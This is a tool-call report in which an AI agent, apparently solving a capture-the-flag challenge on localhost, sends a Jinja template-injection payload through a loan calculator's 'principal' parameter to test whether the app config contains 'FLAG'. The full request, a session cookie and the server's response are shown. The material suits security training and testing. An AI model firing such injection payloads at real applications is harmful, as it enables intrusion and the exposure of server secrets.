# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: config_stringified_flag_upperc
- **Call ID**: 3JD9VuA2X5lhjMIdkWlNEBWaqRz

## Parameters

Parameter generation took **16.84s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "identifier": "config_stringified_flag_uppercase_oracle",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%if 'FLAG' in ('%s' % config)%}{%print(1)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "no"
  },
  "call_expectations": "~3s, if 200+'149' then 'FLAG' appears in config string repr (key or value); if 200+'49' then 'FLAG' not found anywhere in config repr"
}
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%if 'FLAG' in ('%s' % config)%}{%print(1)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (419 bytes):
GET /total_loan_payments?principal=%7B%25if+%27FLAG%27+in+%28%27%25s%27+%25+config%29%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 280ns, connect: 305.08µs, server: 9.56756ms, total: 10.484338ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-79609403.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:47:00 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
